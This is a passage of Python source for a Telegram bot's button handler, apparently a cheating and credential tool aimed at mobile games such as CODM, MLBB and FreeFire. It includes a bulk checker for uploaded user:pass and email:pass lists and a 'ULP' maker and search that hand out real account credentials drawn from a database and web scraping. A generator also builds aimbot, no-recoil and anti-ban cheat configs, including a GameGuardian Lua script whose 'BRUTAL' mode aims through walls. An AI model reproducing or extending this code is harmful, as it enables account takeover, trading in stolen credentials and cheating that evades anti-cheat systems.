    # ── USER LIST / KEY LIST panels (admin only) ──────────────────────────
    if (data in ('TOOL_USERS','TOOL_KEYS') or
            data.startswith('UPAGE_') or data.startswith('KPAGE_') or
            data.startswith('USERS_') or data.startswith('KEYS_')):
        handled = await _handle_userkey_button(query, uid, data, context)
        if handled: return

    # ── TXT CHECKER ───────────────────────────────────────────────────────
    if data == "TOOL_CHECKER":
        if not is_admin(uid):
            await query.message.edit_text(
                f"🔒 *Checker — Admin Only*\n{DIV}\nContact {FEEDBACK_TAG}", parse_mode='Markdown'); return
        btns = [
            [InlineKeyboardButton("🔑 Account (user:pass)",  callback_data='CHK_TYPE_ACCOUNT')],
            [InlineKeyboardButton("📧 Email (email:pass)",   callback_data='CHK_TYPE_EMAIL')],
            [InlineKeyboardButton("🔗 URL / Proxy",          callback_data='CHK_TYPE_PROXY')],
            [InlineKeyboardButton("« Back", callback_data='BACK_MENU')],
        ]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  📄  TXT CHECKER\n╚══════════════════════════╝\n{DIV2}\n"
            f"⚡ Ultra-fast millisecond checking\n"
            f"📦 Max: 100,000 lines\n"
            f"📊 Full account info on every HIT/FREE\n"
            f"📁 Separate ZIP files by category\n"
            f"🔄 *Bot stays active while checking!*\n"
            f"{DIV2}\nChoose checker type:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data.startswith("CHK_TYPE_"):
        chk_type = data.split("CHK_TYPE_")[1]
        context.user_data['checker_type'] = chk_type
        label_map = {"ACCOUNT":"Account (user:pass)","EMAIL":"Email (email:pass)","PROXY":"URL / Proxy"}
        await query.message.edit_text(
            f"📄 *{label_map.get(chk_type, chk_type)}*\n{DIV2}\n"
            f"🎮 Select game type (or AUTO for mixed files):",
            reply_markup=checker_game_keyboard(), parse_mode='Markdown'); return

    if data.startswith("CHK_GAME_"):
        game = data.split("CHK_GAME_")[1]
        context.user_data.update({
            'checker_game': game, 'wait_checker': True,
            'wait_amt': False, 'wait_search': False})
        game_names = {"MLBB":"Mobile Legends","FF":"FreeFire","PUBG":"PUBG","CODM":"CODM",
                      "GENSHIN":"Genshin Impact","GEN":"Generic","AUTO":"Auto-Detect (Mixed)"}
        await query.message.edit_text(
            f"📄 *TXT CHECKER — {game_names.get(game,'Generic')}*\n{DIV2}\n"
            f"📎 Upload your `.txt` file now.\n"
            f"_One entry per line. Max 100,000 lines._\n\n"
            f"🔄 *Bot stays responsive while checking!*\n"
            f"📁 Results arrive as ZIP.", parse_mode='Markdown'); return

    # ── ULP MAKER ─────────────────────────────────────────────────────────
    if data == "TOOL_ULP":
        db_st = _acct_db.stats()
        db_info = f"🗄 DB: `{db_st['unused']:,}` accounts available"
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🗂  ULP MAKER\n╚══════════════════════════╝\n{DIV2}\n"
            f"📋 Format: `user:email:password` or `email:password`\n"
            f"🗄 Uses real database accounts first!\n"
            f"⚡ Falls back to generator if DB empty\n"
            f"🔢 0 – 500,000 lines per request\n"
            f"{db_info}\n{DIV2}\n"
            f"🎮 Choose game filter:",
            reply_markup=ulp_game_keyboard(), parse_mode='Markdown'); return

    if data.startswith("ULP_GAME_"):
        game = data.split("ULP_GAME_")[1]
        context.user_data['ulp_game'] = None if game == "ALL" else game
        await query.message.edit_text(
            f"🗂 *ULP Maker — {'All Games' if game=='ALL' else game}*\n{DIV2}\n"
            f"🔢 How many lines?",
            reply_markup=ulp_amount_keyboard(), parse_mode='Markdown'); return

    if data.startswith("ULP_AMT_"):
        amt_s = data.split("ULP_AMT_")[1]
        if amt_s == "CUSTOM":
            context.user_data['wait_custom_ulp'] = True
            await query.message.edit_text(
                f"🗂 *ULP Maker — Custom Amount*\n{DIV2}\n"
                f"📝 Type a number (1 – 500,000):", parse_mode='Markdown'); return
        await _do_ulp_generate(query, context, uid, int(amt_s)); return

    # ── ULP SEARCH (DB) ───────────────────────────────────────────────────
    if data == "TOOL_ULP_SEARCH":
        db_st = _acct_db.stats()
        context.user_data['wait_ulp_kw'] = True
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🔎  ULP REAL SEARCH\n╚══════════════════════════╝\n{DIV2}\n"
            f"🗄 *DB Status:*\n"
            f"  Total:  `{db_st.get('total',0):,}` accounts\n"
            f"  Unused: `{db_st.get('unused',0):,}` available\n{DIV2}\n"
            f"🌐 Searches DB first → falls back to web scraping (real only)\n"
            f"📊 Supports up to *5,000,000,000* lines (5G)\n"
            f"🚫 *No fake accounts — real data only*\n{DIV2}\n"
            f"📝 Send a *keyword* to search:\n"
            f"_e.g._ `gmail`, `yahoo`, `garena`, `codm`, `mlbb`, `ph`, `id`",
            parse_mode='Markdown'); return

    # ── CONFIG GENERATOR ─────────────────────────────────────────────────
    if data == "TOOL_CONFIG_GEN":
        game_btns = [
            [InlineKeyboardButton("CODM",         callback_data='CFG_GAME_CODM'),
             InlineKeyboardButton("MLBB",          callback_data='CFG_GAME_MLBB')],
            [InlineKeyboardButton("FreeFire",      callback_data='CFG_GAME_FREEFIRE'),
             InlineKeyboardButton("PUBG",          callback_data='CFG_GAME_PUBG')],
            [InlineKeyboardButton("BloodStrike",   callback_data='CFG_GAME_BLOODSTRIKE'),
             InlineKeyboardButton("Roblox",        callback_data='CFG_GAME_ROBLOX')],
            [InlineKeyboardButton("« Back",        callback_data='BACK_MENU')],
        ]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  ⚙️  CONFIG GENERATOR\n╚══════════════════════════╝\n{DIV2}\n"
            f"*Generates game config files with:*\n"
            f"• Aim Assist / Full Aimbot (CODM kapit aim)\n"
            f"• No Recoil / Rapid Fire / Auto Headshot\n"
            f"• Sensitivity Pro / Anti-Ban / Speed\n"
            f"• All config types for CODM, MLBB, FF, PUBG+\n"
            f"• Intensity: 30 / 50 / 70 / 90 / 100 / BRUTAL\n{DIV2}\n"
            f"Select game:",
            reply_markup=InlineKeyboardMarkup(game_btns), parse_mode='Markdown'); return

    if data.startswith("CFG_GAME_"):
        cfg_game = data.split("CFG_GAME_")[1]
        context.user_data['cfg_game'] = cfg_game
        types = CONFIG_TYPES.get(cfg_game, ["ALL_IN_ONE"])
        type_btns = []
        row = []
        for t in types:
            label = t.replace("_", " ")
            row.append(InlineKeyboardButton(label, callback_data=f'CFG_TYPE_{t}'))
            if len(row) == 2: type_btns.append(row); row = []
        if row: type_btns.append(row)
        type_btns.append([InlineKeyboardButton("« Back", callback_data='TOOL_CONFIG_GEN')])
        await query.message.edit_text(
            f"⚙️ *Config Generator — {cfg_game}*\n{DIV2}\nSelect config type:",
            reply_markup=InlineKeyboardMarkup(type_btns), parse_mode='Markdown'); return

    if data.startswith("CFG_TYPE_"):
        cfg_type = data.split("CFG_TYPE_")[1]
        context.user_data['cfg_type'] = cfg_type
        cfg_game = context.user_data.get('cfg_game', 'CODM')
        int_btns = [
            [InlineKeyboardButton("30%",    callback_data='CFG_INT_30'),
             InlineKeyboardButton("50%",    callback_data='CFG_INT_50'),
             InlineKeyboardButton("70%",    callback_data='CFG_INT_70')],
            [InlineKeyboardButton("90%",    callback_data='CFG_INT_90'),
             InlineKeyboardButton("100%",   callback_data='CFG_INT_100'),
             InlineKeyboardButton("BRUTAL", callback_data='CFG_INT_BRUTAL')],
            [InlineKeyboardButton("« Back", callback_data=f'CFG_GAME_{cfg_game}')],
        ]
        await query.message.edit_text(
            f"⚙️ *{cfg_game} — {cfg_type.replace('_',' ')}*\n{DIV2}\n"
            f"Select intensity level:\n"
            f"• 30-70% = Safe, detection-friendly\n"
            f"• 90-100% = Strong, slight detection risk\n"
            f"• BRUTAL = Maximum power (ban risk higher)\n",
            reply_markup=InlineKeyboardMarkup(int_btns), parse_mode='Markdown'); return

    if data.startswith("CFG_INT_"):
        cfg_int  = data.split("CFG_INT_")[1]
        cfg_game = context.user_data.get('cfg_game', 'CODM')
        cfg_type = context.user_data.get('cfg_type', 'AIM_ASSIST_LOCK')
        is_brutal_cfg = cfg_int == "BRUTAL"
        loading  = await query.message.reply_text(
            f"⚙️ Generating {cfg_game} {cfg_type} at {cfg_int} intensity...\n"
            f"📦 Building ZIP with XML + JSON + INI + CFG + LUA + PY files...")
        loop    = asyncio.get_event_loop()
        content = await loop.run_in_executor(
            None, lambda: generate_config(cfg_game, cfg_type, cfg_int))
        # Build ZIP with individual format files
        import zipfile as _zf
        zip_buf = io.BytesIO()
        base_name = f"SENJU_{cfg_game}_{cfg_type}_{cfg_int}"
        p_now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        hyd_p = _hyd_params(cfg_int)

        def _make_xml():
            return f'''<?xml version="1.0" encoding="UTF-8"?>
<SenjuConfig version="5.0" game="{cfg_game}" intensity="{cfg_int}" author="SENJU x HYD" date="{p_now}">
  <AimAssist enabled="true"
    baseStrength="{hyd_p["base_strength"]}"
    lockStrength="{hyd_p["lock_strength"]}"
    softLockAngle="{hyd_p["soft_lock_angle"]}"
    hardLockAngle="{hyd_p["hard_lock_angle"]}"
    autoTrackSpeed="{hyd_p["auto_track_speed"]}"
    targetMagnetism="{hyd_p["target_magnetism"]}"
    rotationMagnetism="{hyd_p["rotation_magnetism"]}"
    frontalConeSize="{hyd_p["frontal_cone_size"]}"
    trackingResponsiveness="{hyd_p["tracking_responsiveness"]}"/>
  <AimingModes
    adsTrackingMultiplier="{hyd_p["ads_tracking_multiplier"]}"
    hipfireTrackingMultiplier="{hyd_p["hipfire_tracking_multiplier"]}"
    adsTransitionSpeed="{hyd_p["ads_transition_speed"]}"
    hipfireSpreadReduction="{hyd_p["hipfire_spread_reduction"]}"/>
  <SnapLock snapSpeed="{hyd_p["snap_lock_speed"]}" snapRange="{hyd_p["snap_lock_range"]}"
    recoveryDelay="{hyd_p["snap_recovery_delay"]}" precision="{hyd_p["snap_precision"]}"
    targetPriority="{hyd_p["snap_target_priority"]}"/>
  <Friction strength="{hyd_p["friction_strength"]}" zoneRadius="{hyd_p["friction_zone_radius"]}"
    slowdownStrength="{hyd_p["aim_slowdown_strength"]}" slowdownRadius="{hyd_p["aim_slowdown_radius"]}"
    dynamicFriction="{hyd_p["dynamic_friction"]}"/>
  <Correction verticalStrength="{hyd_p["vertical_correction_strength"]}"
    horizontalStrength="{hyd_p["horizontal_correction_strength"]}"
    recoilCompensation="{hyd_p["recoil_compensation_strength"]}"
    verticalPattern="{hyd_p["vertical_recoil_pattern"]}"
    horizontalPattern="{hyd_p["horizontal_recoil_pattern"]}"/>
  <TargetPriority weight="{hyd_p["target_priority_weight"]}"
    falloffCurve="{hyd_p["distance_falloff_curve"]}"
    maxDistance="{hyd_p["max_lock_distance"]}" minDistance="{hyd_p["min_lock_distance"]}"
    headMultiplier="{hyd_p["head_priority_multiplier"]}"
    centerMass="{hyd_p["center_mass_priority"]}"/>
  <MotionPrediction strength="{hyd_p["motion_prediction_strength"]}"
    directionPrediction="{hyd_p["target_direction_prediction"]}"
    velocityEstimation="{hyd_p["velocity_estimation"]}"
    accelerationComp="{hyd_p["acceleration_compensation"]}"
    leadAmount="{hyd_p["lead_target_amount"]}"/>
  <Smoothing curve="{hyd_p["smoothing_curve"]}"
    entrySmoothness="{hyd_p["aim_entry_smoothness"]}"
    exitSmoothness="{hyd_p["aim_exit_smoothness"]}"
    blendTime="{hyd_p["transition_blend_time"]}"
    interpolation="{hyd_p["curve_interpolation"]}"/>
  <Reticle dragSpeed="{hyd_p["reticle_drag_speed"]}" dragLimit="{hyd_p["reticle_drag_limit"]}"
    stickinessRadius="{hyd_p["reticle_stickiness_radius"]}"
    snapBackSpeed="{hyd_p["reticle_snap_back_speed"]}"/>
  <Magnet persistenceTime="{hyd_p["magnet_persistence_time"]}"
    breakThreshold="{hyd_p["lock_break_threshold"]}"
    strengthDecay="{hyd_p["magnet_strength_decay"]}"
    reacquisitionTime="{hyd_p["magnet_reacquisition_time"]}"/>
  <MultiTarget switchSpeed="{hyd_p["multi_target_switch_speed"]}"
    priorityCurve="{hyd_p["multi_target_priority_curve"]}"
    switchDelay="{hyd_p["target_switch_delay"]}"
    simultaneousLimit="{hyd_p["simultaneous_target_limit"]}"/>
  <Advanced crosshairGravity="{hyd_p["crosshair_gravity"]}"
    adsTightness="{hyd_p["ads_tightness_factor"]}"
    quickPeek="{hyd_p["quick_peek_assist"]}"
    movementBlend="{hyd_p["movement_assist_blend"]}"
    burstSnap="{hyd_p["burst_entry_snap"]}"
    reacquireSpeed="{hyd_p["aim_reacquire_speed"]}"/>
  <DistanceAdjust closeRange="{hyd_p["close_range_multiplier"]}"
    midRange="{hyd_p["mid_range_multiplier"]}"
    longRange="{hyd_p["long_range_multiplier"]}"
    extremeRange="{hyd_p["extreme_range_multiplier"]}"/>
  <WeaponMods rifle="{hyd_p["rifle_mode_multiplier"]}" sniper="{hyd_p["sniper_mode_multiplier"]}"
    smg="{hyd_p["smg_mode_multiplier"]}" shotgun="{hyd_p["shotgun_mode_multiplier"]}"
    pistol="{hyd_p["pistol_mode_multiplier"]}"/>
  <FineTuning microSensitivity="{hyd_p["micro_adjustment_sensitivity"]}"
    inputLagComp="{hyd_p["input_lag_compensation"]}"
    frameStabilization="{hyd_p["frame_rate_stabilization"]}"
    precisionMode="{hyd_p["precision_mode"]}"
    aggressiveMode="{hyd_p["aggressive_mode"]}"/>
  <AutoRotation enabled="true" speed="{hyd_p["rotation_speed"]}"
    acceleration="{hyd_p["rotation_acceleration"]}"
    damping="{hyd_p["rotation_damping"]}"/>
  <Stability lockStability="{hyd_p["lock_stability_over_time"]}"
    adaptiveTrack="{hyd_p["adaptive_track_adjustment"]}"
    heatSignature="{hyd_p["target_heat_signature_lock"]}"
    weakSpotBias="{hyd_p["weak_spot_bias"]}"
    learningRate="{hyd_p["engagement_learning_rate"]}"/>
  <Environmental noisePenalty="{hyd_p["environment_noise_penalty"]}"
    camouflagePenalty="{hyd_p["camouflage_penalty"]}"
    weatherMultiplier="{hyd_p["weather_effect_multiplier"]}"
    lightingAdjust="{hyd_p["lighting_adjustment"]}"/>
  <AssistFilters enabled="true" friendlyFirePrevention="1.0"
    obstructionDetect="0.95" visibilityCheck="1.0"/>
  <Performance optimization="{'maximum' if is_brutal_cfg else 'high'}"
    cpuLimit="{'0.95' if is_brutal_cfg else '0.85'}"
    memoryAlloc="dynamic"
    threadPriority="{'realtime' if is_brutal_cfg else 'high'}"/>
</SenjuConfig>'''

        def _make_json():
            import json as _j
            return _j.dumps({
                "config_metadata": {
                    "version": "5.0", "game": cfg_game,
                    "config_type": cfg_type, "intensity": cfg_int,
                    "author": "SENJU x HYD", "date": p_now,
                    "tier": "brutal" if is_brutal_cfg else "premium"
                },
                "aim_assist": {
                    "enabled": True,
                    "base_strength": hyd_p["base_strength"],
                    "lock_strength": hyd_p["lock_strength"],
                    "soft_lock_angle": hyd_p["soft_lock_angle"],
                    "hard_lock_angle": hyd_p["hard_lock_angle"],
                    "auto_track_speed": hyd_p["auto_track_speed"],
                    "target_magnetism": hyd_p["target_magnetism"],
                    "rotation_magnetism": hyd_p["rotation_magnetism"],
                    "frontal_cone_size": hyd_p["frontal_cone_size"],
                    "tracking_responsiveness": hyd_p["tracking_responsiveness"],
                    "ads_tracking_multiplier": hyd_p["ads_tracking_multiplier"],
                    "hipfire_tracking_multiplier": hyd_p["hipfire_tracking_multiplier"],
                    "ads_transition_speed": hyd_p["ads_transition_speed"],
                    "hipfire_spread_reduction": hyd_p["hipfire_spread_reduction"],
                    "snap_lock_speed": hyd_p["snap_lock_speed"],
                    "snap_lock_range": hyd_p["snap_lock_range"],
                    "snap_recovery_delay": hyd_p["snap_recovery_delay"],
                    "snap_precision": hyd_p["snap_precision"],
                    "snap_target_priority": hyd_p["snap_target_priority"],
                    "friction_strength": hyd_p["friction_strength"],
                    "friction_zone_radius": hyd_p["friction_zone_radius"],
                    "aim_slowdown_strength": hyd_p["aim_slowdown_strength"],
                    "aim_slowdown_radius": hyd_p["aim_slowdown_radius"],
                    "dynamic_friction": hyd_p["dynamic_friction"],
                    "vertical_correction_strength": hyd_p["vertical_correction_strength"],
                    "horizontal_correction_strength": hyd_p["horizontal_correction_strength"],
                    "recoil_compensation_strength": hyd_p["recoil_compensation_strength"],
                    "vertical_recoil_pattern": hyd_p["vertical_recoil_pattern"],
                    "horizontal_recoil_pattern": hyd_p["horizontal_recoil_pattern"],
                    "target_priority_weight": hyd_p["target_priority_weight"],
                    "distance_falloff_curve": hyd_p["distance_falloff_curve"],
                    "max_lock_distance": hyd_p["max_lock_distance"],
                    "min_lock_distance": hyd_p["min_lock_distance"],
                    "head_priority_multiplier": hyd_p["head_priority_multiplier"],
                    "center_mass_priority": hyd_p["center_mass_priority"],
                    "motion_prediction_strength": hyd_p["motion_prediction_strength"],
                    "target_direction_prediction": hyd_p["target_direction_prediction"],
                    "velocity_estimation": hyd_p["velocity_estimation"],
                    "acceleration_compensation": hyd_p["acceleration_compensation"],
                    "lead_target_amount": hyd_p["lead_target_amount"],
                    "smoothing_curve": hyd_p["smoothing_curve"],
                    "aim_entry_smoothness": hyd_p["aim_entry_smoothness"],
                    "aim_exit_smoothness": hyd_p["aim_exit_smoothness"],
                    "transition_blend_time": hyd_p["transition_blend_time"],
                    "curve_interpolation": hyd_p["curve_interpolation"],
                    "reticle_drag_speed": hyd_p["reticle_drag_speed"],
                    "reticle_drag_limit": hyd_p["reticle_drag_limit"],
                    "reticle_stickiness_radius": hyd_p["reticle_stickiness_radius"],
                    "reticle_snap_back_speed": hyd_p["reticle_snap_back_speed"],
                    "magnet_persistence_time": hyd_p["magnet_persistence_time"],
                    "lock_break_threshold": hyd_p["lock_break_threshold"],
                    "magnet_strength_decay": hyd_p["magnet_strength_decay"],
                    "magnet_reacquisition_time": hyd_p["magnet_reacquisition_time"],
                    "multi_target_switch_speed": hyd_p["multi_target_switch_speed"],
                    "multi_target_priority_curve": hyd_p["multi_target_priority_curve"],
                    "target_switch_delay": hyd_p["target_switch_delay"],
                    "simultaneous_target_limit": hyd_p["simultaneous_target_limit"],
                    "crosshair_gravity": hyd_p["crosshair_gravity"],
                    "ads_tightness_factor": hyd_p["ads_tightness_factor"],
                    "quick_peek_assist": hyd_p["quick_peek_assist"],
                    "movement_assist_blend": hyd_p["movement_assist_blend"],
                    "burst_entry_snap": hyd_p["burst_entry_snap"],
                    "aim_reacquire_speed": hyd_p["aim_reacquire_speed"],
                    "environment_noise_penalty": hyd_p["environment_noise_penalty"],
                    "camouflage_penalty": hyd_p["camouflage_penalty"],
                    "weather_effect_multiplier": hyd_p["weather_effect_multiplier"],
                    "lighting_adjustment": hyd_p["lighting_adjustment"],
                    "lock_stability_over_time": hyd_p["lock_stability_over_time"],
                    "adaptive_track_adjustment": hyd_p["adaptive_track_adjustment"],
                    "target_heat_signature_lock": hyd_p["target_heat_signature_lock"],
                    "weak_spot_bias": hyd_p["weak_spot_bias"],
                    "engagement_learning_rate": hyd_p["engagement_learning_rate"],
                    "close_range_multiplier": hyd_p["close_range_multiplier"],
                    "mid_range_multiplier": hyd_p["mid_range_multiplier"],
                    "long_range_multiplier": hyd_p["long_range_multiplier"],
                    "extreme_range_multiplier": hyd_p["extreme_range_multiplier"],
                    "rifle_mode_multiplier": hyd_p["rifle_mode_multiplier"],
                    "sniper_mode_multiplier": hyd_p["sniper_mode_multiplier"],
                    "smg_mode_multiplier": hyd_p["smg_mode_multiplier"],
                    "shotgun_mode_multiplier": hyd_p["shotgun_mode_multiplier"],
                    "pistol_mode_multiplier": hyd_p["pistol_mode_multiplier"],
                    "micro_adjustment_sensitivity": hyd_p["micro_adjustment_sensitivity"],
                    "input_lag_compensation": hyd_p["input_lag_compensation"],
                    "frame_rate_stabilization": hyd_p["frame_rate_stabilization"],
                    "precision_mode": hyd_p["precision_mode"],
                    "aggressive_mode": hyd_p["aggressive_mode"],
                },
                "auto_rotation": {
                    "enabled": True,
                    "rotation_speed": hyd_p["rotation_speed"],
                    "rotation_acceleration": hyd_p["rotation_acceleration"],
                    "rotation_damping": hyd_p["rotation_damping"],
                },
                "assist_filters": {
                    "enabled": True, "friendly_fire_prevention": 1.0,
                    "obstruction_detection": 0.95, "target_visibility_check": 1.0,
                },
                "performance": {
                    "optimization_level": "maximum" if is_brutal_cfg else "high",
                    "cpu_usage_limit": 0.95 if is_brutal_cfg else 0.85,
                    "memory_allocation": "dynamic",
                    "thread_priority": "realtime" if is_brutal_cfg else "high",
                }
            }, indent=4)

        def _make_ini():
            return (
                f"[ConfigMetadata]\nVersion=5.0\nGame={cfg_game}\n"
                f"ConfigType={cfg_type}\nIntensity={cfg_int}\n"
                f"Author=SENJU x HYD\nDate={p_now}\n"
                f"Tier={'BRUTAL' if is_brutal_cfg else 'PREMIUM'}\n\n"
                f"[AimAssist]\nEnabled=1\n"
                + "\n".join(f"{k[0].upper()+k[1:].replace('_','')}={v}" for k,v in hyd_p.items()) +
                f"\n\n[AutoRotation]\nEnabled=1\n"
                f"RotationSpeed={hyd_p['rotation_speed']}\n"
                f"RotationAcceleration={hyd_p['rotation_acceleration']}\n"
                f"RotationDamping={hyd_p['rotation_damping']}\n\n"
                f"[AssistFilters]\nEnabled=1\nFriendlyFirePrevention=1.0\n"
                f"ObstructionDetection=0.95\nTargetVisibilityCheck=1.0\n\n"
                f"[Performance]\nOptimizationLevel={'maximum' if is_brutal_cfg else 'high'}\n"
                f"CpuUsageLimit={'0.95' if is_brutal_cfg else '0.85'}\n"
                f"MemoryAllocation=dynamic\n"
                f"ThreadPriority={'realtime' if is_brutal_cfg else 'high'}\n"
            )

        def _make_cfg():
            lines = [
                f"# ================================================================",
                f"# SENJU VIP x HYD — {cfg_game} {cfg_type}",
                f"# Intensity : {cfg_int}{'  (BRUTAL MODE — max values 60-100)' if is_brutal_cfg else ''}",
                f"# Generated : {p_now}",
                f"# @SenJUModz | t.me/SenjuChannel",
                f"# ================================================================",
                "",
                "# === AIM ASSIST SETTINGS ==="
            ]
            for k, v in hyd_p.items():
                lines.append(f"aim_{k}={v}")
            lines += [
                "",
                "# === AUTO ROTATION ===",
                "rotation_enabled=1",
                f"rotation_speed={hyd_p['rotation_speed']}",
                f"rotation_acceleration={hyd_p['rotation_acceleration']}",
                f"rotation_damping={hyd_p['rotation_damping']}",
                "",
                "# === ASSIST FILTERS ===",
                "filters_enabled=1",
                "filters_friendly_fire_prevention=1.0",
                "filters_obstruction_detection=0.95",
                "filters_target_visibility_check=1.0",
                "",
                "# === PERFORMANCE ===",
                f"performance_optimization_level={'maximum' if is_brutal_cfg else 'high'}",
                f"performance_cpu_usage_limit={'0.95' if is_brutal_cfg else '0.85'}",
                "performance_memory_allocation=dynamic",
                f"performance_thread_priority={'realtime' if is_brutal_cfg else 'high'}",
                "",
                "# ================================================================",
                "# END OF CONFIGURATION",
                "# ================================================================",
            ]
            return "\n".join(lines)

        def _make_lua():
            brutal_block = ""
            if is_brutal_cfg:
                brutal_block = (
                    f"\n-- BRUTAL MODE EXTRAS\n"
                    f"aim_config.aim_through_walls = 1\n"
                    f"aim_config.auto_fire_on_lock = 1\n"
                    f"aim_config.multi_target_lock = 1\n"
                    f"aim_config.aim_bone_target = 'HEAD'\n"
                    f"aim_config.snap_instant = 1\n"
                    f"aim_config.prediction_full = 1\n"
                )
            kv = "\n".join(f"  {k} = {v}," for k,v in hyd_p.items())
            return (
                f"-- ================================================================\n"
                f"-- SENJU VIP x HYD — {cfg_game} {cfg_type}\n"
                f"-- Intensity : {cfg_int}{'  (BRUTAL MODE)' if is_brutal_cfg else ''}\n"
                f"-- Generated : {p_now}\n"
                f"-- @SenJUModz | t.me/SenjuChannel\n"
                f"-- ================================================================\n\n"
                f"local aim_config = {{\n{kv}\n}}\n"
                f"{brutal_block}\n"
                f"local auto_rotation = {{\n"
                f"  enabled = true,\n"
                f"  rotation_speed = {hyd_p['rotation_speed']},\n"
                f"  rotation_acceleration = {hyd_p['rotation_acceleration']},\n"
                f"  rotation_damping = {hyd_p['rotation_damping']},\n"
                f"}}\n\n"
                f"local assist_filters = {{\n"
                f"  enabled = true,\n"
                f"  friendly_fire_prevention = 1.0,\n"
                f"  obstruction_detection = 0.95,\n"
                f"  target_visibility_check = 1.0,\n"
                f"}}\n\n"
                f"local performance = {{\n"
                f"  optimization_level = '{'maximum' if is_brutal_cfg else 'high'}',\n"
                f"  cpu_usage_limit = {'0.95' if is_brutal_cfg else '0.85'},\n"
                f"  memory_allocation = 'dynamic',\n"
                f"  thread_priority = '{'realtime' if is_brutal_cfg else 'high'}',\n"
                f"}}\n\n"
                f"function applyAimConfig()\n"
                f"  gg.toast('[SENJU] {cfg_game} {cfg_type} — {cfg_int} LOADED')\n"
                f"  setAimStrength(aim_config.base_strength, aim_config.lock_strength)\n"
                f"  setTargetMagnetism(aim_config.target_magnetism, aim_config.rotation_magnetism)\n"
                f"  setConeSize(aim_config.frontal_cone_size)\n"
                f"  setSnapLock(aim_config.snap_lock_speed, aim_config.snap_lock_range, aim_config.snap_precision)\n"
                f"  setRecoilComp(aim_config.vertical_correction_strength, aim_config.horizontal_correction_strength)\n"
                f"  setPrediction(aim_config.motion_prediction_strength, aim_config.lead_target_amount)\n"
                f"  setSmoothing(aim_config.smoothing_curve)\n"
                f"  setMultiTarget(aim_config.simultaneous_target_limit, aim_config.multi_target_switch_speed)\n"
                f"  setRotation(auto_rotation.rotation_speed, auto_rotation.rotation_damping)\n"
                f"  gg.sleep(math.random(10, 50))\n"
                f"  print('[SENJU] Config applied successfully — Intensity: {cfg_int}')\n"
                f"end\n\n"
                f"-- Auto-restart loop\n"
                f"applyAimConfig()\n"
                f"while true do\n"
                f"  gg.sleep(5000)\n"
                f"  if not isRunning() then applyAimConfig() end\n"
                f"end\n\n"
                f"return {{\n"
                f"  aim_config = aim_config,\n"
                f"  auto_rotation = auto_rotation,\n"
                f"  assist_filters = assist_filters,\n"
                f"  performance = performance,\n"
                f"  apply = applyAimConfig\n"
                f"}}\n"
            )

        def _make_py():
            kv = "\n".join(f"            '{k}': {v}," for k,v in hyd_p.items())
            return (
                f"#!/usr/bin/env python3\n"
                f"# -*- coding: utf-8 -*-\n"
                f'"""\n'
                f"{'='*56}\n"
                f"SENJU VIP x HYD — {cfg_game} {cfg_type}\n"
                f"Intensity : {cfg_int}{'  (BRUTAL MODE — max values 60-100)' if is_brutal_cfg else ''}\n"
                f"Generated : {p_now}\n"
                f"Author    : SENJU x HYD\n"
                f"@SenJUModz | t.me/SenjuChannel\n"
                f"{'='*56}\n"
                f'"""\n\n'
                f"class AimAssistConfig:\n"
                f"    def __init__(self):\n"
                f"        self.metadata = {{\n"
                f"            'version': '5.0', 'game': '{cfg_game}',\n"
                f"            'config_type': '{cfg_type}', 'intensity': '{cfg_int}',\n"
                f"            'author': 'SENJU x HYD', 'date': '{p_now}',\n"
                f"            'tier': '{'brutal' if is_brutal_cfg else 'premium'}'\n"
                f"        }}\n"
                f"        self.aim_assist = {{\n"
                f"{kv}\n"
                f"        }}\n"
                f"        self.auto_rotation = {{\n"
                f"            'enabled': True,\n"
                f"            'rotation_speed': {hyd_p['rotation_speed']},\n"
                f"            'rotation_acceleration': {hyd_p['rotation_acceleration']},\n"
                f"            'rotation_damping': {hyd_p['rotation_damping']},\n"
                f"        }}\n"
                f"        self.assist_filters = {{\n"
                f"            'enabled': True,\n"
                f"            'friendly_fire_prevention': 1.0,\n"
                f"            'obstruction_detection': 0.95,\n"
                f"            'target_visibility_check': 1.0,\n"
                f"        }}\n"
                f"        self.performance = {{\n"
                f"            'optimization_level': '{'maximum' if is_brutal_cfg else 'high'}',\n"
                f"            'cpu_usage_limit': {'0.95' if is_brutal_cfg else '0.85'},\n"
                f"            'memory_allocation': 'dynamic',\n"
                f"            'thread_priority': '{'realtime' if is_brutal_cfg else 'high'}',\n"
                f"        }}\n\n"
                f"    def get_all_settings(self):\n"
                f"        return {{\n"
                f"            'metadata': self.metadata,\n"
                f"            'aim_assist': self.aim_assist,\n"
                f"            'auto_rotation': self.auto_rotation,\n"
                f"            'assist_filters': self.assist_filters,\n"
                f"            'performance': self.performance,\n"
                f"        }}\n\n"
                f"    def apply_settings(self):\n"
                f"        print(f'[SENJU] Applying {{self.metadata[\"game\"]}} {{self.metadata[\"intensity\"]}} config...')\n"
                f"        return self.get_all_settings()\n\n"
                f"def main():\n"
                f"    config = AimAssistConfig()\n"
                f"    settings = config.apply_settings()\n"
                f"    print(f'Configuration loaded: {{config.metadata}}')\n"
                f"    print(f'Total setting categories: {{len(settings)}}')\n"
                f"    print('[SENJU] Config ready — Intensity: {cfg_int}')\n"
                f"    return settings\n\n"
                f"if __name__ == '__main__':\n"
                f"    print('{'='*56}')\n"
                f"    print('SENJU VIP x HYD — {cfg_game} {cfg_int}')\n"
                f"    print('{'='*56}')\n"
                f"    main()\n"
            )

        def _make_readme():
            return (
                f"SENJU VIP x HYD CONFIG PACKAGE\n{'='*50}\n"
                f"Game      : {cfg_game}\n"
                f"Config    : {cfg_type}\n"
                f"Intensity : {cfg_int}{'  (BRUTAL MODE)' if is_brutal_cfg else ''}\n"
                f"Generated : {p_now}\n"
                f"Author    : SENJU x HYD — @SenJUModz\n"
                f"Channel   : t.me/SenjuChannel\n\n"
                f"FILES INCLUDED:\n"
                f"  {base_name}.xml   — XML format (mod menu / game config folder)\n"
                f"  {base_name}.json  — JSON format (JSON-compatible mod menus)\n"
                f"  {base_name}.ini   — INI format  (classic config format)\n"
                f"  {base_name}.cfg   — CFG format  (direct config injection)\n"
                f"  {base_name}.lua   — LUA script  (GameGuardian Lua executor)\n"
                f"  {base_name}.py    — Python class (Python injector / research)\n\n"
                f"HOW TO USE:\n"
                f"  XML/INI/CFG : Copy to /sdcard/Android/data/<game>/files/\n"
                f"  JSON        : Load in JSON-compatible mod menu\n"
